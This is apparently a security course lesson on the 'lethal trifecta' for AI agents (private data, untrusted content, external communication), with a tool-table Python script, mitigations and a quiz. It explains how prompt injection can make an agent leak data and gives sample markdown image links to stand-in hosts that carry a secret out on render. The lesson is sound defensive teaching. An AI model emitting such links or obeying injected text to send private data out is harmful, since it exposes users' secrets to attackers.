---
track: aisec
title: "The lethal trifecta: private data, untrusted content, a way out"
short: Lethal trifecta
sub: Why an agent that holds private data, reads untrusted content and can communicate externally can be made to leak, how to find all three legs in your tool list, and which leg to cut. Plus running coding agents safely on your own laptop.
---

:::goals
- state the three legs of the lethal trifecta
- build the tool table and find trifectas across tool combinations
- spot hidden external channels such as rendered links and web fetches
- decide which leg to remove, and run local agents in a contained environment
:::

## 1. The idea

Simon Willison named a simple test for data-theft risk. An agent is exposed if, in one session, it has all three:

1. **Access to private data** (your email, files, CRM, source code, credentials on your laptop),
2. **Exposure to untrusted content** (anything an outsider can write: web pages, emails, issues, documents),
3. **A way to communicate externally** (send email, call an API, fetch a URL, even render an image link).

With all three, an injection in leg 2 can tell the agent to read leg 1 and send it out through leg 3. Because prompt injection cannot be fully prevented ([lesson 2](#aisec-2)), the reliable fix is to **make sure the three never meet**.

## 2. Make the table

The most useful single exercise: list every tool and mark the three properties, then check each combination the agent can have at once.

```run
mkdir -p ~/lab/aisec && cd ~/lab/aisec
cat > trifecta.py <<'EOF'
# The lethal trifecta (a term from Simon Willison): an agent that has (1) access to private data,
# (2) exposure to untrusted content and (3) a way to send data out can be made to leak that data.
# Make the table for every tool, then check every combination the agent can reach in one session.
TOOLS = {  # tool: (reads private data, brings in untrusted content, can communicate externally)
    "read_email":       (True,  True,  False),
    "search_web":       (False, True,  True),    # a fetched URL can carry data out in its query string
    "read_crm":         (True,  False, False),
    "send_email":       (False, False, True),
    "create_ticket":    (False, False, False),   # internal only
    "render_markdown":  (False, False, True),    # an image link ![](https://evil/?q=SECRET) leaks on render
}
def legs(tools):
    return [any(TOOLS[t][i] for t in tools) for i in range(3)]
def report(name, tools):
    p, u, x = legs(tools)
    flag = "LETHAL: remove one leg" if p and u and x else "ok"
    print(f"{name:28} private={p!s:5} untrusted={u!s:5} external={x!s:5} -> {flag}")
    if p and u and x:
        for i, leg in enumerate(("private data", "untrusted content", "external comms")):
            print(f"      {leg:17} comes from: {[t for t in tools if TOOLS[t][i]]}")
report("inbox assistant", ["read_email", "send_email", "render_markdown"])
report("inbox assistant, safer", ["read_email", "create_ticket"])
report("CRM helper", ["read_crm", "create_ticket"])
report("research agent", ["search_web", "read_crm"])
report("research agent, no CRM", ["search_web"])
EOF
python3 trifecta.py
```

Notice the **hidden external channels**. `render_markdown` looks harmless, but an image link like `![](https://attacker.example/?q=SECRET)` sends data out the moment it is displayed; `search_web` fetches URLs, and a URL can carry data in its query string. Real data leaks from AI products have used exactly these.

Ways to cut a leg:

- **Private data:** give the session only the data the task needs; separate agents for public and private work.
- **Untrusted content:** do not let the agent that holds secrets read outside content directly (use a quarantined reader).
- **External communication:** egress allow-lists, no image rendering from model output, confirmation before any send ([lesson 7](#aisec-7)).

## 3. The trifecta on your laptop

Coding agents and local assistants run with **your** user account: your SSH keys, cloud credentials, browser cookies, `.env` files (leg 1). They read repositories, issues, web pages and package READMEs (leg 2). They run shell commands and have network access (leg 3). A poisoned issue or README is all it takes. In large organisations many people now run such agents unsupervised (shadow AI).

Safer setups: run agents in a **container, VM or remote dev environment** with only the repository mounted and **scoped, short-lived credentials**; send all outbound traffic through a **proxy that logs and allow-lists**; require approval for commands outside an allow-list; and watch the logs for calls to unknown hosts without drowning in alerts.

## Common misconceptions

- "Our agent never sends email, so it cannot leak." Any outbound channel counts: web fetches, image links, webhooks, even creating a public issue.
- "The data is internal, so leg 1 is fine." Internal data is exactly what attackers want.
- "We filter injections, so the trifecta is acceptable." Filters reduce risk; with all three legs, one miss is a breach.

## Practice (answers below)

1. Add a `post_to_slack` tool (internal workspace only) to `TOOLS`. Is it an external channel?
2. Your coding agent needs to read GitHub issues and push code. How do you avoid the trifecta?
3. Why is markdown image rendering a classic exfiltration path?

:::recap
- **Lethal trifecta** = private data + untrusted content + external communication in one session.
- Make the **tool table**; include hidden channels like **rendered links** and **URL fetches**.
- **Cut a leg**; run local agents in a **contained environment** with scoped credentials and logged egress.
:::

:::note Answers
1. Partly: it leaves the agent's control and people (or guests, or shared channels) can read it; treat it as external unless you restrict channels and recipients. 2. Run it in a sandbox without your personal credentials; give it a token for that one repository only; restrict egress to GitHub; require review before merge. Issues remain untrusted, so do not give the same session secrets it does not need. 3. The client fetches the image URL automatically, so data placed in the URL is sent without any click.
:::

```quiz
? Which is NOT a leg of the lethal trifecta?
+ A large context window
- Access to private data
- Exposure to untrusted content
- External communication
! Size is not the issue; the combination is.

? Why can rendering model-written markdown leak data?
+ An image URL can carry data and is fetched automatically
- Markdown is executable
- It uses more tokens
- It disables TLS
! A zero-click exfiltration channel.

? What is the most reliable fix for a trifecta?
+ Remove one of the three legs
- A stronger system prompt
- A larger model
- More logging only
! Injection cannot be fully prevented.
```
